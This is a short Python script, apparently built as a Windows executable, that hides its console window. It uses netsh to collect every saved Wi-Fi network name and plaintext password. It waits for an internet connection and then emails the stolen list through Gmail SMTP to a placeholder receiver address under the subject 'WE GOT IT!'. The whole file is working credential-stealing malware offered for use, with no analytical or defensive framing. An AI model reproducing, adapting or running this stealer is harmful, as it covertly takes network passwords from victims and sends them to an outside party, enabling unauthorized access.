# Hide console (pyinstaller issue with -w flag)
import ctypes
whnd = ctypes.windll.kernel32.GetConsoleWindow()
if whnd != 0:
    ctypes.windll.user32.ShowWindow(whnd, 0)

# imports
import subprocess
import re
import socket
import time
import smtplib


def test_conn():  # to test internet connection
    try:
        socket.create_connection(('Google.com', 80))
        return True
    except:
        return False


# Get saved profiles
command_output = subprocess.run(["netsh", "wlan", "show", "profiles"], capture_output=True).stdout.decode()
profile_names = (re.findall("All User Profile     : (.*)\r", command_output))
wifi_list = list()
if len(profile_names) != 0:
    for name in profile_names:
        wifi_profile = dict()
        profile_info = subprocess.run(
            ["netsh", "wlan", "show", "profile", name], capture_output=True).stdout.decode()
        if re.search("Security key           : Absent", profile_info):
            continue
        else:
            wifi_profile["ssid"] = name
            profile_info_pass = subprocess.run(
                ["netsh", "wlan", "show", "profile", name, "key=clear"], capture_output=True).stdout.decode()
            password = re.search(
                "Key Content            : (.*)\r", profile_info_pass)
            if password == None:
                wifi_profile["password"] = None
            else:
                wifi_profile["password"] = password[1]
            wifi_list.append(wifi_profile)

# Empty list
if not wifi_list:
    wifi_list.append("No profile has been found! Sorry :(")

# Wait until device get connected to internet
while True:
    if test_conn():
        break
    time.sleep(1)  # to not slow down machine

# Email credentials used to send wifi_list
# If gmail activate 'less secure apps' (at https://myaccount.google.com/lesssecureapps)
EMAIL_ADDR = 'sender.email'
EMAIL_PASS = 'sender.password'

# Send wifi_list to a mail
msg = "Subject: WE GOT IT!\n\n"
for network in wifi_list:
    msg += str(network) + '\n'
with smtplib.SMTP_SSL('smtp.gmail.com', 465) as smtp:
    smtp.login(EMAIL_ADDR, EMAIL_PASS)
    smtp.sendmail(EMAIL_ADDR, 'receiver.email', msg)

quit()